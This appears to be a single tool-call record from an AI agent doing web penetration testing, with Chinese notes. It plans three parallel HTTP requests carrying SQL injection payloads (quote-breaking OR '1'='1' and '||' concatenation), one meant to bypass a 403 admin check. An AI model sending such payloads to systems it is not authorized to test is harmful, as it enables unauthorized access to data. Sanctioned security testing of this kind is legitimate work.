# Action Call Record

## Action

- Name: tool_compose
- Human Readable Thought: 并行测试LIKE通配符与算术表达式绕过

## Params

```json
{"@action":"tool_compose","human_readable_thought":"并行测试LIKE通配符与算术表达式绕过","identifier":"test_like_and_arithmetic_bypass","next_movements":[{"id":"test_like_wildcard_bypass","op":"doing"},{"id":"test_arithmetic_expression","op":"doing"}],"tool_compose_payload":"[{\"call_id\":\"like_wildcard\",\"tool_name\":\"do_http_request\",\"call_intent\":\"发送 back-end\\\" OR \\\"1\\\"=\\\"1 观察是否返回全量数据(200+非空数组)确认OR逻辑执行\",\"depends_on\":[]},{\"call_id\":\"arithmetic_concat\",\"tool_name\":\"do_http_request\",\"call_intent\":\"发送 back-end\\\"||\\\"1 测试SQLite/PostgreSQL字符串拼接运算符是否触发SQL执行\",\"depends_on\":[]},{\"call_id\":\"private_like\",\"tool_name\":\"do_http_request\",\"call_intent\":\"发送 private\\\" OR \\\"1\\\"=\\\"1 利用403基线对比，若返回200则确认OR绕过admin检查\",\"depends_on\":[]}]"}
```

